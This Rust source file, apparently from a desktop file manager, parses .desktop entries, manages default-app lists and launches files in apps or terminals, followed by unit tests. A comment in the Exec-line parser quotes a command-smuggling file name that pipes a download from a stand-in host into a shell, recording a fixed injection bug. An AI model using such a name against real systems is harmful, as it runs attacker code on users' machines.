//! Opening things: with the app your desktop has for the type, with another one you pick, in a
//! terminal. Apps are read from their .desktop entries; a command line from one is split into
//! words the way the desktop entry spec says and never handed to a shell.

use std::ffi::OsString;
use std::path::{Path, PathBuf};
use std::process::Command;

use crate::util;
use crate::i18n::{tr, trf};

#[derive(Clone, Debug, PartialEq)]
pub struct App {
    /// its entry's file name: "org.gnome.Loupe.desktop"
    pub id: String,
    pub name: String,
    pub exec: String,
    pub icon: String,
    pub terminal: bool,
    pub mimes: Vec<String>,
    pub shown: bool,
    /// where its entry is (%k)
    pub location: PathBuf,
    /// the folder it asks to be started in (Path=), if any
    pub dir: Option<PathBuf>,
}

fn parse(id: &str, text: &str) -> Option<App> {
    let mut inside = false;
    let (mut name, mut exec, mut icon, mut mimes, mut dir) = (None, None, String::new(), Vec::new(), None);
    let mut own = None;
    let (mut terminal, mut hidden, mut nodisplay, mut is_app) = (false, false, false, false);
    for l in text.lines() {
        let l = l.trim();
        if l.starts_with('[') {
            inside = l == "[Desktop Entry]";
            continue;
        }
        if !inside {
            continue;
        }
        let Some((k, v)) = l.split_once('=') else { continue };
        let (k, v) = (k.trim(), v.trim());
        match k {
            "Name" => name = Some(v.to_string()),
            // (its name in the language spoken, when it has one: "Name[es]=Visor de imágenes")
            _ if own.is_none() && !v.is_empty() && k.strip_prefix("Name[").and_then(|x| x.strip_suffix(']')).is_some_and(crate::i18n::speaks) => own = Some(v.to_string()),
            "Exec" => exec = Some(v.to_string()),
            "Icon" => icon = v.to_string(),
            "Path" if !v.is_empty() => dir = Some(PathBuf::from(v)), // (not words)
            "Type" => is_app = v == "Application",
            "Terminal" => terminal = v == "true",
            "Hidden" => hidden = v == "true",
            "NoDisplay" => nodisplay = v == "true",
            "MimeType" => mimes = v.split(';').map(|m| m.trim().to_string()).filter(|m| !m.is_empty()).collect(),
            _ => {}
        }
    }
    if !is_app || hidden {
        return None;
    }
    Some(App { id: id.to_string(), name: own.or(name)?, exec: exec?, icon, terminal, mimes, shown: !nodisplay, location: PathBuf::new(), dir })
}

/// each entry's file: where, which, how long, when written
type Stamp = Vec<(PathBuf, u64, u64, i64, i64)>;

/// the icons you gave your apps in Monolith (Settings → Apps & startup → App icons): app → icon
fn own_icons() -> std::collections::BTreeMap<String, String> {
    let v: serde_json::Value = std::fs::read_to_string(util::monolith_settings()).ok().and_then(|t| serde_json::from_str(&t).ok()).unwrap_or_default();
    icons_in(&v)
}
fn icons_in(v: &serde_json::Value) -> std::collections::BTreeMap<String, String> {
    // (a picture that's gone: the app's own again, as the shell has it)
    let there = |i: &&str| !i.is_empty() && (!i.starts_with('/') || Path::new(i).is_file());
    v["icons"]["apps"].as_object().into_iter().flatten().filter_map(|(id, x)| Some((format!("{id}.desktop"), x["icon"].as_str().filter(there)?.to_string()))).collect()
}

/// every app installed (yours shadow the system's of the same name). Read again when an app is
/// put in or taken out (its folders changed): the first list stayed for as long as Strata ran
/// (#611). (An app's entry is kept for good once read: menus hold on to it. Only one of each,
/// though: every change kept a whole new list beside the old ones (#58))
pub fn apps() -> &'static [&'static App] {
    use std::sync::Mutex;
    type Now = (Stamp, std::collections::BTreeMap<String, String>, std::time::Instant, &'static [&'static App]);
    static NOW: Mutex<Option<Now>> = Mutex::new(None);
    let mut now = NOW.lock().unwrap_or_else(|e| e.into_inner());
    let dirs: Vec<PathBuf> = util::data_dirs().into_iter().map(|d| d.join("applications")).collect();
    // (looked at again at most every two seconds)
    if let Some((stamp, icons, at, list)) = now.as_mut() {
        if at.elapsed() < std::time::Duration::from_secs(2) {
            return list;
        }
        *at = std::time::Instant::now();
        let fresh = stamps(&dirs);
        if fresh == *stamp && own_icons() == *icons {
            return list;
        }
    }
    let stamp = stamps(&dirs);
    let icons = own_icons();
    let mut read = read_apps(&dirs);
    for a in &mut read {
        if let Some(i) = icons.get(&a.id) {
            a.icon = i.clone();
        }
    }
    let list = kept_once(read);
    *now = Some((stamp, icons, std::time::Instant::now(), list));
    list
}

/// a list of apps, each one the entry kept before when nothing of it changed (only what is new
/// or changed is kept anew, and the short list of where they are)
fn kept_once(apps: Vec<App>) -> &'static [&'static App] {
    static KEPT: std::sync::Mutex<Vec<&'static App>> = std::sync::Mutex::new(Vec::new());
    let mut kept = KEPT.lock().unwrap_or_else(|e| e.into_inner());
    let list: Vec<&'static App> = apps
        .into_iter()
        .map(|a| match kept.iter().find(|k| ***k == a) {
            Some(k) => *k,
            None => {
                let k: &'static App = Box::leak(Box::new(a));
                kept.push(k);
                k
            }
        })
        .collect();
    Box::leak(list.into_boxed_slice())
}

/// what the apps folders hold and when each entry was last written: one put in or taken out, and
/// one changed where it is, which leaves its folder's own time as it was (#1223)
fn stamps(dirs: &[PathBuf]) -> Stamp {
    use std::os::unix::fs::MetadataExt;
    fn walk(d: &Path, v: &mut Stamp, deep: usize) {
        let Ok(rd) = std::fs::read_dir(d) else { return };
        for e in rd.flatten() {
            let p = e.path();
            // (what a link points at: that is what's read)
            let Ok(m) = std::fs::metadata(&p) else { continue };
            if m.is_dir() {
                if deep < 8 {
                    walk(&p, v, deep + 1);
                }
            } else if p.extension().is_some_and(|x| x == "desktop") {
                v.push((p, m.ino(), m.len(), m.mtime(), m.mtime_nsec()));
            }
        }
    }
    let mut v = Vec::new();
    for d in dirs {
        walk(d, &mut v, 0);
    }
    v
}

fn read_apps(dirs: &[PathBuf]) -> Vec<App> {
    let mut out: Vec<App> = Vec::new();
    // (every id seen, a hidden one too: yours with Hidden=true hides the system's of that id;
    // it was let through again (#612))
    let mut seen = std::collections::HashSet::new();
    fn walk(dir: &Path, prefix: &str, out: &mut Vec<App>, seen: &mut std::collections::HashSet<String>) {
        let Ok(rd) = std::fs::read_dir(dir) else { return };
        for e in rd.flatten() {
            let p = e.path();
            let name = e.file_name().to_string_lossy().into_owned();
            if p.is_dir() {
                walk(&p, &format!("{prefix}{name}-"), out, seen);
            } else if name.ends_with(".desktop") {
                let id = format!("{prefix}{name}");
                if !seen.insert(id.clone()) {
                    continue;
                }
                if let Some(mut a) = std::fs::read_to_string(&p).ok().and_then(|t| parse(&id, &t)) {
                    a.location = p.clone();
                    out.push(a);
                }
            }
        }
    }
    for d in dirs {
        walk(d, "", &mut out, &mut seen);
    }
    out.sort_by(|a, b| util::natural_cmp(&a.name, &b.name));
    out
}

/// the apps an ini list names for a type, in its order: `under` its group's heading
fn named(text: &str, under: &str, mime: &str) -> Vec<String> {
    let mut inside = false;
    let mut v: Vec<String> = Vec::new();
    for l in text.lines() {
        let l = l.trim();
        if l.starts_with('[') {
            inside = l == under;
        } else if let Some((_, ids)) = l.split_once('=').filter(|(k, _)| inside && k.trim() == mime) {
            v.extend(ids.split(';').map(str::trim).filter(|s| !s.is_empty()).map(String::from));
        }
    }
    v
}

fn app_of(id: &str) -> Option<&'static App> {
    apps().iter().copied().find(|a| a.id == id)
}

/// this desktop's names, as its own list of default apps is called after them
fn desktops() -> Vec<String> {
    std::env::var("XDG_CURRENT_DESKTOP").unwrap_or_default().split(':').filter(|d| !d.is_empty() && !d.contains('/')).map(str::to_lowercase).collect()
}

/// the app chosen for a type (mimeapps.list: yours, then the system's; in each place the one of
/// this desktop alone, "kde-mimeapps.list", before the one for all)
pub fn default_for(mime: &str) -> Option<&'static App> {
    let desktops = desktops();
    let mut files = Vec::new();
    let mut both = |dir: PathBuf| {
        files.extend(desktops.iter().map(|d| dir.join(format!("{d}-mimeapps.list")))); // (not words)
        files.push(dir.join("mimeapps.list"));
    };
    both(util::config_dir());
    for d in util::data_dirs() {
        both(d.join("applications"));
    }
    files.extend(util::data_dirs().into_iter().map(|d| d.join("applications/defaults.list")));
    files.iter().filter_map(|f| std::fs::read_to_string(f).ok()).find_map(|t| named(&t, "[Default Applications]", mime).iter().find_map(|id| app_of(id)))
}

/// the app a double-click opens a type with: the one chosen for it, else one that says it opens it
/// (in the desktop's own order), else the same for the kind it is made of (a .docx is a zip, a .md
/// is text). None: no app is known, and which one is asked.
/// (Looked up here by the type the choice is saved under. xdg-open works the type out by what is in
/// the file: a .docx was a zip to it and a .md plain text, so an app chosen for those was never used)
pub fn opener(mime: &str) -> Option<&'static App> {
    let mut types = vec![mime.to_string()];
    let mut i = 0;
    while i < types.len() && types.len() < 24 {
        for m in crate::mime::db().made_of(&types[i]) {
            if m != "application/octet-stream" && !types.contains(&m) {
                types.push(m);
            }
        }
        i += 1;
    }
    types.iter().find_map(|m| {
        let listed = || util::data_dirs().iter().filter_map(|d| std::fs::read_to_string(d.join("applications/mimeinfo.cache")).ok()).find_map(|t| named(&t, "[MIME Cache]", m).iter().find_map(|id| app_of(id)));
        default_for(m).or_else(listed).or_else(|| apps().iter().copied().find(|a| a.mimes.iter().any(|x| x == m)))
    })
}

/// a file's type: by its name, else text when that is what is in it, else any data
pub fn type_of(path: &Path, by_name: &str) -> String {
    if !by_name.is_empty() {
        return by_name.into();
    }
    // (a file only: a pipe would be waited on for ever)
    let head = || {
        use std::io::Read;
        std::fs::metadata(path).ok().filter(|m| m.is_file() && m.len() > 0)?;
        let mut v = Vec::new();
        std::fs::File::open(path).ok()?.take(4096).read_to_end(&mut v).ok()?;
        Some(v)
    };
    let text = head().is_some_and(|v| {
        !v.contains(&0)
            && match std::str::from_utf8(&v) {
                Ok(_) => true,
                // (a letter cut in two by the end of what was read)
                Err(e) => e.error_len().is_none(),
            }
    });
    if text { "text/plain" } else { "application/octet-stream" }.into()
}

/// a type as it is said: the database's words, else the ending of the files it is about
pub fn said(mime: &str, files: &[PathBuf]) -> String {
    if mime == "application/octet-stream" {
        return tr("files of an unknown type").into();
    }
    let name = files.first().and_then(|p| p.file_name()).map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    crate::mime::db().describe(mime, &name)
}

/// the apps that say they open a type: the chosen one first
pub fn apps_for(mime: &str) -> Vec<&'static App> {
    let mut v: Vec<&'static App> = Vec::new();
    if let Some(d) = default_for(mime) {
        v.push(d);
    }
    let general = if mime.starts_with("text/") { "text/plain" } else { "" };
    for a in apps() {
        if (a.mimes.iter().any(|m| m == mime) || (!general.is_empty() && a.mimes.iter().any(|m| m == general))) && !v.iter().any(|x| x.id == a.id) {
            v.push(a);
        }
    }
    v
}

/// an Exec line as words, the files put where it asks for them (%f %F %u %U), or at the end
pub fn exec_argv(exec: &str, files: &[PathBuf]) -> Vec<OsString> {
    exec_argv_of(exec, files, None)
}

fn exec_argv_of(exec: &str, files: &[PathBuf], app: Option<&App>) -> Vec<OsString> {
    read_exec(exec, files, app).argv
}

/// an Exec line read, once for everything there's to know of it
struct Read {
    argv: Vec<OsString>,
    /// it takes one file (%f, %u), or a list (%F, %U)
    one: bool,
    many: bool,
}

/// …with its app's name (%c), icon (%i) and entry (%k) put in too: dropped, a launcher's
/// "--name %c %F" took the first file for the name (#616). The files' names as they are, bytes that
/// aren't text too: two of those became one name, of neither (#1274)
fn read_exec(exec: &str, files: &[PathBuf], app: Option<&App>) -> Read {
    use std::os::unix::ffi::{OsStrExt, OsStringExt};
    // (a word: what's in it so far; whether it was put in quotes, so that an empty one counts; a
    // field in it that had nothing to give)
    #[derive(Default)]
    struct Word {
        text: Vec<u8>,
        any: bool,
        lacks: bool,
    }
    let mut r = Read { argv: Vec::new(), one: false, many: false };
    let (mut cur, mut quoted) = (Word::default(), false);
    let mut chars = exec.chars().peekable();
    let flush = |out: &mut Vec<OsString>, cur: &mut Word| {
        let w = std::mem::take(cur);
        // (--title "" keeps its empty title: the first file was taken for it (#1276))
        if !w.text.is_empty() || w.any && !w.lacks {
            out.push(OsString::from_vec(w.text));
        }
    };
    let as_asked = |f: &PathBuf, k: char| if matches!(k, 'u' | 'U') { util::uri_of(f).into_bytes() } else { f.as_os_str().as_bytes().to_vec() };
    let put = |cur: &mut Word, t: &[u8], quoted: bool| if quoted { cur.text.extend(util::shell_quote_bytes(t)) } else { cur.text.extend_from_slice(t) };
    while let Some(ch) = chars.next() {
        match ch {
            '"' => {
                quoted = !quoted;
                cur.any = true;
            }
            '\\' if quoted => {
                if let Some(n) = chars.next() {
                    cur.text.extend(n.to_string().bytes());
                }
            }
            c if c.is_whitespace() && !quoted => flush(&mut r.argv, &mut cur),
            '%' => match chars.next() {
                Some('%') => cur.text.push(b'%'),
                // (inside a quoted word, as `sh -c "tool %f"` has it: the name shell-quoted, as GLib
                // does. Put in as it is, "a;curl evil|sh;.txt" ran what came after the ";")
                // (%u and %U are addresses, file:///…: an app that takes only those turned a plain
                // path away (#615))
                Some(k @ ('f' | 'u')) => {
                    r.one = true;
                    match files.first() {
                        Some(f) => put(&mut cur, &as_asked(f, k), quoted),
                        None => cur.lacks = true,
                    }
                }
                Some(k @ ('F' | 'U')) if quoted => {
                    r.many = true;
                    cur.lacks |= files.is_empty();
                    for (i, f) in files.iter().enumerate() {
                        if i > 0 {
                            cur.text.push(b' ');
                        }
                        put(&mut cur, &as_asked(f, k), true);
                    }
                }
                Some(k @ ('F' | 'U')) => {
                    r.many = true;
                    flush(&mut r.argv, &mut cur);
                    r.argv.extend(files.iter().map(|f| OsString::from_vec(as_asked(f, k))));
                }
                Some('c') => match app.filter(|a| !a.name.is_empty()) {
                    Some(a) => put(&mut cur, a.name.as_bytes(), quoted),
                    None => cur.lacks = true,
                },
                Some('k') => match app.filter(|a| !a.location.as_os_str().is_empty()) {
                    Some(a) => put(&mut cur, a.location.as_os_str().as_bytes(), quoted),
                    None => cur.lacks = true,
                },
                Some('i') if !quoted => {
                    if let Some(a) = app.filter(|a| !a.icon.is_empty()) {
                        flush(&mut r.argv, &mut cur);
                        r.argv.push("--icon".into());
                        r.argv.push(a.icon.clone().into());
                    }
                }
                Some(_) => cur.lacks = true,
                None => cur.text.push(b'%'),
            },
            c => cur.text.extend(c.to_string().bytes()),
        }
    }
    flush(&mut r.argv, &mut cur);
    if !r.one && !r.many {
        r.argv.extend(files.iter().map(|f| f.clone().into_os_string()));
    }
    r
}

/// the terminal to use, as words: Monolith's (Settings → Search), $TERMINAL, else one that is installed
pub fn terminal_argv() -> Vec<String> {
    let monolith = std::fs::read_to_string(util::monolith_settings()).ok().and_then(|t| serde_json::from_str::<serde_json::Value>(&t).ok()).and_then(|j| j["search"]["terminal"].as_str().map(String::from)).filter(|s| !s.trim().is_empty());
    let named = monolith.or_else(|| std::env::var("TERMINAL").ok().filter(|s| !s.trim().is_empty()));
    if let Some(v) = named.map(|t| exec_argv(&t, &[]).into_iter().filter_map(|w| w.into_string().ok()).collect::<Vec<String>>()).filter(|v| v.first().is_some_and(|c| util::has(c))) {
        // (words after the program are how it runs a command: "kitty -e"; not wanted for a bare terminal)
        return vec![v[0].clone()];
    }
    ["kitty", "foot", "alacritty", "ghostty", "wezterm", "konsole", "gnome-terminal", "ptyxis", "xfce4-terminal", "xterm"].iter().find(|t| util::has(t)).map(|t| vec![t.to_string()]).unwrap_or_default()
}

pub fn terminal_here(dir: &Path) -> Result<(), String> {
    let argv = terminal_argv();
    let Some(prog) = argv.first() else { return Err(tr("No terminal app was found").into()) };
    let mut c = Command::new(prog);
    c.args(&argv[1..]).current_dir(dir);
    util::spawn_detached(&mut c).map_err(|e| trf("Couldn't start {}: {}", &[&prog, &e]))
}

/// a terminal that shows this command and runs it once Enter is pressed there: nothing is installed
/// before you've seen what does it, and a password is asked for by the command itself (#82)
pub fn terminal_ask(command: &str) -> Result<(), String> {
    let argv = terminal_argv();
    let Some(prog) = argv.first() else { return Err(tr("No terminal app was found").into()) };
    let mut c = Command::new(prog);
    c.args(&argv[1..]).args(runs(prog)).args(["sh", "-c", ASKED, "sh", command, tr("This installs rar, RARLAB's program:"), tr("Press Enter to run it, or close this window to leave it."), tr("Press Enter to close this window.")]).current_dir(util::home());
    util::spawn_detached(&mut c).map_err(|e| trf("Couldn't start {}: {}", &[&prog, &e]))
}

const ASKED: &str = r#"printf '%s\n\n    %s\n\n%s ' "$2" "$1" "$3"; read -r _ || exit 0; sh -c "$1"; printf '\n%s ' "$4"; read -r _"#;

/// how each terminal is given a command to run
fn runs(prog: &str) -> &'static [&'static str] {
    match prog.rsplit('/').next().unwrap_or(prog) {
        "kitty" | "foot" | "footclient" | "xdg-terminal-exec" => &[],
        "wezterm" => &["start", "--"],
        "gnome-terminal" | "ptyxis" | "kgx" => &["--"],
        "xfce4-terminal" => &["-x"],
        _ => &["-e"],
    }
}

/// the token the apps started next are given: the desktop's word that your click or key here opened
/// them, so that one that runs already may come forward with the file
static TOKEN: std::sync::Mutex<Option<String>> = std::sync::Mutex::new(None);

/// `f` starts apps, each given this token
pub fn with_token<T>(token: Option<String>, f: impl FnOnce() -> T) -> T {
    *TOKEN.lock().unwrap_or_else(|e| e.into_inner()) = token;
    let r = f();
    *TOKEN.lock().unwrap_or_else(|e| e.into_inner()) = None;
    r
}

/// started, with the token. (None: Strata's own, from when it was started, isn't passed on)
pub fn start(c: &mut Command) -> std::io::Result<()> {
    match TOKEN.lock().unwrap_or_else(|e| e.into_inner()).as_ref() {
        Some(t) => c.env("XDG_ACTIVATION_TOKEN", t).env("DESKTOP_STARTUP_ID", t),
        None => c.env_remove("XDG_ACTIVATION_TOKEN").env_remove("DESKTOP_STARTUP_ID"),
    };
    util::spawn_detached(c)
}

/// opened with the app the desktop has for it
pub fn open(path: &Path) -> Result<(), String> {
    let prog = ["xdg-open", "gio"].into_iter().find(|p| util::has(p)).ok_or(tr("Opening files needs xdg-open"))?;
    let mut c = Command::new(prog);
    if prog == "gio" {
        c.arg("open");
    }
    c.arg(path).current_dir(path.parent().unwrap_or(Path::new("/")));
    start(&mut c).map_err(|e| trf("Couldn't open it: {}", &[&e]))
}

/// an Exec line that takes one file at a time (%f, %u and no %F, %U): several files start it once
/// for each, as the desktop does; it showed only the first one (#136). (Read as it is when it's
/// started: the %F in "%%F" is no list of files, and the others were left out (#1275))
fn one_at_a_time(exec: &str) -> bool {
    let r = read_exec(exec, &[], None);
    r.one && !r.many
}

/// how many of the files (from the first on) the app was started with, and why it stopped there
/// when it did: all of them, or as many as started before one failed. Only the error came back,
/// so the ones already handed over were left out of Recent (#989)
pub fn open_with(app: &App, files: &[PathBuf]) -> (usize, Option<String>) {
    each_or_all(files, one_at_a_time(&app.exec), |some| open_with_one(app, some))
}

/// `start` given the files one at a time, or all at once: how many it took before it failed
fn each_or_all(files: &[PathBuf], one_each: bool, mut start: impl FnMut(&[PathBuf]) -> Result<(), String>) -> (usize, Option<String>) {
    if files.len() > 1 && one_each {
        for (n, f) in files.iter().enumerate() {
            if let Err(e) = start(std::slice::from_ref(f)) {
                return (n, Some(e));
            }
        }
        return (files.len(), None);
    }
    match start(files) {
        Ok(()) => (files.len(), None),
        Err(e) => (0, Some(e)),
    }
}

/// what to say when opening several files: nothing when all were opened; else why some weren't
/// (`failed` of those tried couldn't be started, with the first one's reason; `left` weren't
/// tried, so as not to open too many at once). Whether it is an error comes with it
pub fn opened_text(started: usize, failed: usize, left: usize, why: Option<&str>) -> Option<(String, bool)> {
    let total = started + failed + left;
    let why = why.unwrap_or(tr("Couldn't open it"));
    match (failed, left) {
        (0, 0) => None,
        (0, _) => Some((trf("Opened {} of the {} files: the other {} weren't, so as not to open too many at once. Select them and open them next", &[&started, &total, &left]), false)),
        // (none opened: the reason alone, as for one file)
        (_, 0) if started == 0 => Some((why.to_string(), true)),
        (_, 0) => Some((trf("Opened {} of the {} files: the other {} couldn't be opened ({})", &[&started, &total, &failed, &why]), true)),
        _ => Some((trf("Opened {} of the {} files: {} couldn't be opened ({}), and the other {} weren't tried, so as not to open too many at once. Select them and open them next", &[&started, &total, &failed, &why, &left]), true)),
    }
}

fn open_with_one(app: &App, files: &[PathBuf]) -> Result<(), String> {
    let mut argv = exec_argv_of(&app.exec, files, Some(app));
    if app.terminal {
        let mut t = terminal_argv();
        if t.is_empty() {
            return Err(tr("No terminal app was found").into());
        }
        // (each terminal's own way: some took "-e" for one word and opened without the file)
        let how = runs(&t[0]);
        t.extend(how.iter().map(|w| w.to_string()));
        argv = t.into_iter().map(OsString::from).chain(argv).collect();
    }
    let Some(prog) = argv.first() else { return Err(trf("{} has no command", &[&app.name])) };
    let mut c = Command::new(prog);
    c.args(&argv[1..]);
    // (the folder its entry asks for, else the first file's: it was always the file's, and an
    // app that loads its own files from there failed (#716))
    if let Some(d) = app.dir.as_deref().filter(|d| d.is_dir()).or_else(|| files.first().and_then(|f| f.parent())) {
        c.current_dir(d);
    }
    start(&mut c).map_err(|e| trf("Couldn't start {}: {}", &[&app.name, &e]))
}

/// a program run as it is (an AppImage, a script that can run)
/// a file that can be run (its run bit set)
pub fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path).is_ok_and(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
}

pub fn run(path: &Path) -> Result<(), String> {
    let mut c = Command::new(path);
    c.current_dir(path.parent().unwrap_or(Path::new("/")));
    start(&mut c).map_err(|e| trf("Couldn't run it: {}", &[&e]))
}

/// this app from now on for a type
pub fn set_default(app: &App, mime: &str) -> Result<(), String> {
    if default_for(mime).is_some_and(|a| a.id == app.id) {
        return Ok(());
    }
    // (the list that decides: this desktop's own ("kde-mimeapps.list") when that names an app for
    // the type, else the one for all. xdg-mime writes only the one for all: the choice didn't hold,
    // and the apps the other desktops had there were lost for it (#1222))
    let mine = desktops().iter().map(|d| util::config_dir().join(format!("{d}-mimeapps.list"))).find(|f| std::fs::read_to_string(f).is_ok_and(|t| named(&t, "[Default Applications]", mime).iter().any(|id| app_of(id).is_some())));  // (not words)
    let f = mine.unwrap_or_else(|| util::config_dir().join("mimeapps.list"));
    // (a list that is a link, into a folder of dotfiles: what it points at is written, not the link)
    let f = std::fs::canonicalize(&f).unwrap_or(f);
    let mut was = None;
    util::edit_file(&f, |t| {
        let new = with_default(&t, &app.id, mime);
        was = Some((t, new.clone()));
        Ok(Some(new))
    })?;
    if default_for(mime).is_some_and(|a| a.id == app.id) {
        return Ok(());
    }
    // (it didn't take: the list as it was, unless somebody wrote it since)
    if let Some((old, new)) = was {
        let _ = util::edit_file(&f, |t| Ok((t == new).then_some(old)));
    }
    Err(tr("Couldn't make it the default").into())
}

/// a mimeapps.list with this app chosen for a type, the ones it had after it, and all else in it
/// as it was
fn with_default(text: &str, id: &str, mime: &str) -> String {
    let mut ids = vec![id.to_string()];
    ids.extend(named(text, "[Default Applications]", mime).into_iter().filter(|x| x != id));
    // (one alone as xdg-mime writes it, without the ; that ends a list)
    let line = if ids.len() == 1 { format!("{mime}={id}") } else { format!("{mime}={};", ids.join(";")) };
    let mut out: Vec<String> = Vec::new();
    let (mut inside, mut done) = (false, false);
    for l in text.lines() {
        if l.trim().starts_with('[') {
            inside = l.trim() == "[Default Applications]";
            out.push(l.into());
            if inside && !done {
                out.push(line.clone());
                done = true;
            }
        } else if !(inside && l.split_once('=').is_some_and(|(k, _)| k.trim() == mime)) {
            out.push(l.into());
        }
    }
    if !done {
        if out.last().is_some_and(|l| !l.is_empty()) {
            out.push(String::new());
        }
        out.extend(["[Default Applications]".to_string(), line]);
    }
    out.join("\n") + "\n"
}

#[cfg(test)]
mod tests {
    /// the icon you gave an app in Monolith's settings, a name or a picture that's there
    #[test]
    fn an_apps_icon_from_the_settings() {
        let v = serde_json::json!({ "icons": { "apps": { "firefox": { "icon": "web-browser", "was": "firefox" }, "gone": { "icon": "/no/such.png" }, "odd": 1 } } });
        assert_eq!(icons_in(&v).into_iter().collect::<Vec<_>>(), [("firefox.desktop".to_string(), "web-browser".to_string())]);
        assert!(icons_in(&serde_json::Value::Null).is_empty());
    }

    /// an app's entry is kept once, however often the list is read again (#58)
    #[test]
    fn the_same_app_is_kept_once() {
        let app = |name: &str| App { id: format!("{name}.desktop"), name: name.into(), exec: name.into(), icon: String::new(), terminal: false, mimes: Vec::new(), shown: true, location: PathBuf::new(), dir: None };
        let a = kept_once(vec![app("kept-once-a"), app("kept-once-b")]);
        let b = kept_once(vec![app("kept-once-a"), app("kept-once-b"), app("kept-once-c")]);
        assert!(std::ptr::eq(a[0], b[0]) && std::ptr::eq(a[1], b[1]));
        assert_eq!(b.len(), 3);
        let mut changed = app("kept-once-a");
        changed.exec = "other".into();
        let c = kept_once(vec![changed]);
        assert!(!std::ptr::eq(a[0], c[0]) && c[0].exec == "other");
    }

    use super::*;

    /// the choice goes in the list that decides, and the one for all stays (#1222).
    /// (Runs alone: it sets the desktop's name and folders)
    #[test]
    #[ignore]
    fn the_desktop_s_own_list_is_the_one_changed() {
        let d = std::env::temp_dir().join(format!("strata-default-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        let (conf, apps_dir) = (d.join("conf"), d.join("data/applications"));
        std::fs::create_dir_all(&conf).unwrap();
        std::fs::create_dir_all(&apps_dir).unwrap();
        for id in ["one", "two", "three"] {
            std::fs::write(apps_dir.join(format!("{id}.desktop")), format!("[Desktop Entry]\nType=Application\nName={id}\nExec={id} %f\n")).unwrap();
        }
        unsafe { std::env::set_var("XDG_CONFIG_HOME", &conf) };
        unsafe { std::env::set_var("XDG_DATA_HOME", d.join("data")) };
        unsafe { std::env::set_var("XDG_DATA_DIRS", d.join("none")) };
        unsafe { std::env::set_var("XDG_CURRENT_DESKTOP", "Test:GNOME") };
        let all = "[Default Applications]\ntext/x=two.desktop;three.desktop;\n";
        std::fs::write(conf.join("mimeapps.list"), all).unwrap();
        std::fs::write(conf.join("test-mimeapps.list"), "[Default Applications]\ntext/x=one.desktop\n").unwrap();
        let app = |id: &str| app_of(&format!("{id}.desktop")).unwrap();
        set_default(app("three"), "text/x").unwrap();
        assert_eq!(default_for("text/x").unwrap().id, "three.desktop");
        assert_eq!(std::fs::read_to_string(conf.join("mimeapps.list")).unwrap(), all);
        assert_eq!(std::fs::read_to_string(conf.join("test-mimeapps.list")).unwrap(), "[Default Applications]\ntext/x=three.desktop;one.desktop;\n");
        // (a type this desktop's own list says nothing of: in the one for all)
        set_default(app("one"), "text/y").unwrap();
        assert!(std::fs::read_to_string(conf.join("mimeapps.list")).unwrap().contains("text/y=one.desktop\n"));
        // (an app that isn't there can't be it: nothing is left changed)
        let before = std::fs::read_to_string(conf.join("mimeapps.list")).unwrap();
        let gone = App { id: "gone.desktop".into(), ..app("one").clone() };
        assert!(set_default(&gone, "text/y").is_err());
        assert_eq!(std::fs::read_to_string(conf.join("mimeapps.list")).unwrap(), before);
        let _ = std::fs::remove_dir_all(&d);
    }

    /// an entry changed where it is, a new one, one in a folder of its own: each is noticed (#1223)
    #[test]
    fn an_entry_changed_in_place_is_noticed() {
        let d = std::env::temp_dir().join(format!("strata-stamps-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(d.join("kde/deep")).unwrap();
        let (a, b) = (d.join("a.desktop"), d.join("kde/deep/b.desktop"));
        std::fs::write(&a, "Exec=one").unwrap();
        std::fs::write(&b, "Exec=one").unwrap();
        let dirs = [d.clone()];
        let first = stamps(&dirs);
        assert_eq!(first.len(), 2);
        assert_eq!(first, stamps(&dirs));
        for f in [&a, &b] {
            let before = stamps(&dirs);
            std::thread::sleep(std::time::Duration::from_millis(20));
            std::fs::write(f, "Exec=two").unwrap();
            assert_ne!(before, stamps(&dirs), "{}", f.display());
        }
        let _ = std::fs::remove_dir_all(&d);
    }

    /// an app chosen for a type is written among the others, in place of the one before
    #[test]
    fn a_choice_is_written_into_the_list() {
        assert_eq!(with_default("", "a.desktop", "text/x"), "[Default Applications]\ntext/x=a.desktop\n");
        let was = "[Added Associations]\ntext/x=b.desktop;\n\n[Default Applications]\ntext/y=y.desktop\ntext/x=b.desktop\n";
        let now = with_default(was, "a.desktop", "text/x");
        assert_eq!(now, "[Added Associations]\ntext/x=b.desktop;\n\n[Default Applications]\ntext/x=a.desktop;b.desktop;\ntext/y=y.desktop\n");
        assert_eq!(named(&now, "[Default Applications]", "text/x"), ["a.desktop", "b.desktop"]);
        assert_eq!(named(&now, "[Default Applications]", "text/z"), Vec::<String>::new());
        // (the ones it had stay after it, each once (#1222))
        assert_eq!(with_default("[Default Applications]\nt=b.desktop;a.desktop;c.desktop;\n", "a.desktop", "t"), "[Default Applications]\nt=a.desktop;b.desktop;c.desktop;\n");
        assert_eq!(with_default("[Added Associations]\nq=r\n", "a.desktop", "t"), "[Added Associations]\nq=r\n\n[Default Applications]\nt=a.desktop\n");
    }

    /// a file whose name says nothing is text when text is in it
    #[test]
    fn what_is_in_a_nameless_file_says_its_type() {
        let d = std::env::temp_dir().join(format!("strata-type-{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        let f = |n: &str, b: &[u8]| {
            std::fs::write(d.join(n), b).unwrap();
            d.join(n)
        };
        assert_eq!(type_of(&f("a", "héllo\n".as_bytes()), ""), "text/plain");
        assert_eq!(type_of(&f("b", &[1, 0, 2]), ""), "application/octet-stream");
        assert_eq!(type_of(&f("c", &[0xff, 0xfe, 0x41]), ""), "application/octet-stream");
        assert_eq!(type_of(&f("d", &[1, 0, 2]), "image/png"), "image/png");
        let mut cut = "é".repeat(3000).into_bytes();
        cut.insert(0, b'a');
        assert_eq!(type_of(&f("e", &cut), ""), "text/plain", "a letter cut in two");
        assert_eq!(type_of(&d.join("none"), ""), "application/octet-stream");
        let _ = std::fs::remove_dir_all(&d);
    }

    /// an app started once for each file: the ones it took before one failed are said, not
    /// lost with the error (#989)
    #[test]
    fn the_files_started_before_a_failure_are_counted() {
        let files = [PathBuf::from("/x/a"), PathBuf::from("/x/b"), PathBuf::from("/x/c")];
        let mut seen = Vec::new();
        let r = each_or_all(&files, true, |some| {
            seen.push(some.to_vec());
            if some[0] == Path::new("/x/c") { Err("no".to_string()) } else { Ok(()) }
        });
        assert_eq!(r, (2, Some("no".to_string())));
